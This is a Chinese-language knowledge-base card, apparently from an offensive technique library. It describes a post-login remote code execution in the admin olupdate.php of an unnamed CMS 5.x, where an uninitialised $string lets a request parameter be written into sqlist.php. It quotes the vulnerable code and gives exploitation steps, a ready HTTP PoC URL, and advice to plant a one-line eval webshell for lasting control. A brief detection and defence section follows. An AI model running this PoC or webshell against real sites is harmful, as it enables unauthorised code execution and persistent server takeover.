---
id: web-php-rce-cms5-olupdate-sqlfile-string-sqlist-write
title: 某 CMS 5.x 后台 olupdate.php SQL 导出写文件缺陷：sqlfile 传字符串使 is_array 判假、$string 保持请求值；tableid 调大到 ≥ 表数跳过 $sqlfile[] 赋值报错，file_put_contents 写 update/<addr>/sqlist.php getshell
type: scenario
domain: web
path: web/php/rce
technique: cms5-olupdate-sqlfile-string-sqlist-write
tags:
- php
- cms
- rce
- olupdate
- sqlfile
- string
- file-put-contents
- admin
- sqlist
- getshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: 5.x（原文：6.0 版本已修复）
verification:
  verified_by: verifier-V1475
  verified_at: '2026-12-21T14:59:21+08:00'
  notes: 已对照原文 0x04 核对：action=sql 且 sqlfile 非数组时 is_array 判假、$string 保持请求值，file_put_contents 写 ../update/$addr/sqlist.php；tableid 调大（示例 1000，原文称 >=44 即可）使 trim($sqldump) 为空跳过 $sqlfile[] 字符串下标报错，与原文一致；payload 与回显 shell 地址（admin/update/12313/sqlist.php）与原文一致。affected_versions 5.x/6.0 修复为原文表述；dedup 复核无同链卡。
url: /docs/web/php/rce/web-php-rce-cms5-olupdate-sqlfile-string-sqlist-write/
draft: false
kb_aliases:
- olupdate.php sqlist.php getshell
- 后台 SQL 导出 sqlfile 字符串 $string
- is_array($sqlfile) 跳过 $string 初始化
- update/<addr>/sqlist.php 写 webshell
- tableid=1000 跳过 sqlfile[] 报错
- 某 CMS 5.x 备份 getshell
---

## 一句话结论

某 CMS 5.x 的 `admin/system/olupdate.php` 在 `action=sql`、`$sqlfile` 不是数组时，仍执行 `if(is_array($sqlfile)) $string = "<?php ...";` 然后 `file_put_contents("../update/$addr/sqlist.php", $string)`：`is_array` 判假时 `$string` 不被重新赋值，保持请求参数 `string` 的全局变量值 → 任意 PHP 内容写到 `admin/update/<addr>/sqlist.php`。直接传 `sqlfile=1` 会让循环里的 `$sqlfile[]=$bakfile` 触发字符串下标报错，故把 `tableid` 调大（原文 1000，≥ 表数 44 即可）让循环体与 `$sqlfile[]` 一行都不执行、`$sqldump` 为空，流程直达写 `sqlist.php`。

## 原理

- **代码分支**（`admin/system/olupdate.php` 约 326-360 行，原文摘录）：
  ```php
  $num=1; $random = met_rand(6); $date=date('Ymd',time());
  require_once '../system/database/global.func.php';
  do{
      $sqldump = ''; $startrow = '';
      $tables=tableprearray($tablepre); $sizelimit=2048;
      $tableid = isset($tableid) ? $tableid - 1 : 0;
      $startfrom = isset($startfrom) ? intval($startfrom) : 0;
      $tablenumber = count($tables);
      for($i = $tableid; $i < $tablenumber && strlen($sqldump) < $sizelimit * 1000; $i++){
          $sqldump .= sql_dumptable($tables[$i], $startfrom, strlen($sqldump));
          $startfrom = 0;
      }
      $startfrom = $startrow; $tableid = $i;
      if(trim($sqldump)){
          $sqlfile[]=$bakfile = "../update/$addr/{$con_db_name}_{$date}_{$random}_{$num}.sql";
          ...
          if(!file_put_contents($bakfile, $sqldump)){ dl_error(...); }
      }
      $num++;
  }
  while(trim($sqldump));
  if(is_array($sqlfile)) $string = "<?php\n \$sqlfile = ".var_export($sqlfile, true)."; ?>";
  filetest("../update/$addr/sqlist.php");
  if(!file_put_contents("../update/$addr/sqlist.php",$string)){
      dl_error(...);
  }
  ```
- **`$string` 未初始化即使用**：`is_array($sqlfile)` 为假时 `$string` 保持请求参数 `string` 的值（该 CMS 公共包含把请求参数注册成同名全局变量）→ 攻击者控制写入 `sqlist.php` 的内容。
- **为什么直接 `sqlfile=1` 会失败**：`$sqlfile[]=$bakfile` 对字符串做 `[]` 赋值在 PHP 中是致命错误，脚本在写文件前就终止；必须让 `trim($sqldump)` 恒为假，循环体不进入，才绕过该赋值。
- **绕过手段**：`tableid=1000` → `$tableid = 999`，表数量 `$tablenumber` 约 44 以内（原文称 ≥44 即可），`for($i=999; $i < $tablenumber...)` 不执行 → `$sqldump=''`，`if(trim($sqldump))` 假；`$i` 保持 999，`while(trim($sqldump))` 直接结束。`$sqlfile` 仍是请求里的字符串，`is_array` 假 → `$string` 仍是请求值 → `file_put_contents("../update/$addr/sqlist.php", $string)`。
- **写文件**：`$addr` 也由请求控制（目录名），落点为 `admin/update/<addr>/sqlist.php`，内容即请求 `string`（如 `<?php phpinfo();?>`），Web 直接访问执行。
- **前提**：后台管理员权限（`admin/system/`）；参数 `sqlfile`、`string`、`addr`、`tableid` 能被正常接收为全局变量。

## 触发条件

- 目标为某 CMS 5.x（原文：6.0 已修复），后台可访问 `admin/system/olupdate.php` 且能走到 `action=sql` 的 SQL 导出分支。
- 攻击者拥有后台管理员权限。
- `sqlfile` 传成字符串（如 `sqlfile=1`）使 `is_array($sqlfile)` 为假，且 `$string` 可由请求参数控制。
- 可传 `tableid` 足够大（≥ 表总数，原文示例 1000）使循环不执行，避开 `$sqlfile[]` 字符串下标致命错误。
- `admin/update/` 目录可写、可被 Web 访问。

## 利用步骤

1. 登录后台管理员。
2. 发送请求：
   `http://xxx.com/admin/system/olupdate.php?action=sql&sqlfile=1&string=<?php phpinfo();?>&addr=12313&tableid=1000`
   - `action=sql` 进入 SQL 导出分支；`sqlfile=1` 令 `is_array($sqlfile)` 为假；
   - `string` 为要写入的 PHP 内容；`addr` 为输出目录名；`tableid=1000` 跳过导出循环，避免 `$sqlfile[]` 报错。
3. 访问 `http://xxx.com/admin/update/12313/sqlist.php`，执行写入的 PHP。
4. 需要长期控制时把 `string` 换成一句话 webshell（如 `<?php @eval($_GET[1]);?>`），文件名固定为 `sqlist.php`，无需后缀过滤绕过。

## PoC

```http
GET /admin/system/olupdate.php?action=sql&sqlfile=1&string=<?php%20phpinfo();?>&addr=12313&tableid=1000 HTTP/1.1
Host: xxx.com
Cookie: <管理员会话>

# 访问生成的 shell
GET /admin/update/12313/sqlist.php HTTP/1.1
Host: xxx.com
```

原文给出的可执行 URL（浏览器自动编码）与回显 shell 地址：

```text
http://xxx.com/admin/system/olupdate.php?action=sql&sqlfile=1&string=<?php phpinfo();?>&addr=12313&tableid=1000
http://xxx.com/admin/update/12313/sqlist.php
```

## 变体与关联

- 同文章同 CMS 的其他两处：[[web-php-rce-cms5-physical-copyfile-icon-backslash-getshell]]（Copyfile 任意文件复制）、[[web-php-rce-cms5-physical-copyindx-fmodule-type-injection]]（Copyindx 代码注入）。
- 同类「后台写 PHP 文件 getshell」：[[web-php-rce-phpcms-block-template-cache-write-include]]。
- 变体：`string` 换任意 PHP；`addr` 用不同目录名；`tableid` 只要 ≥ 表总数（原文示例 1000）即可；也可用 `sqlfile[]=1`（数组）走正常分支生成 `$string` 的 `var_export` 版本，但那样 `$string` 会被覆盖成 dump 列表而非任意代码。
- 边界：若 `$sqlfile` 未传（null），`$sqlfile[]=...` 会把它初始化成数组（`is_array` 为真），`$string` 被覆盖，不能得到任意内容；所以需传非数组字符串。修复（初始化 `$string`/校验 `$addr`/`text`）或升级 6.0 即失效。

## 检测与防御

- 升级到 6.0（原文）。
- `is_array($sqlfile)` 为假时先显式给 `$string` 赋安全默认值或直接拒绝；对 `addr` 做白名单；禁止请求参数注册为全局变量。
- 检测：`olupdate.php?action=sql` 请求中 `sqlfile` 为字符串、`tableid` 异常大（如 1000）、出现 `string` 参数；`admin/update/*/sqlist.php` 新建或内容出现 `<?php`；非导出流程访问 `admin/update/`。
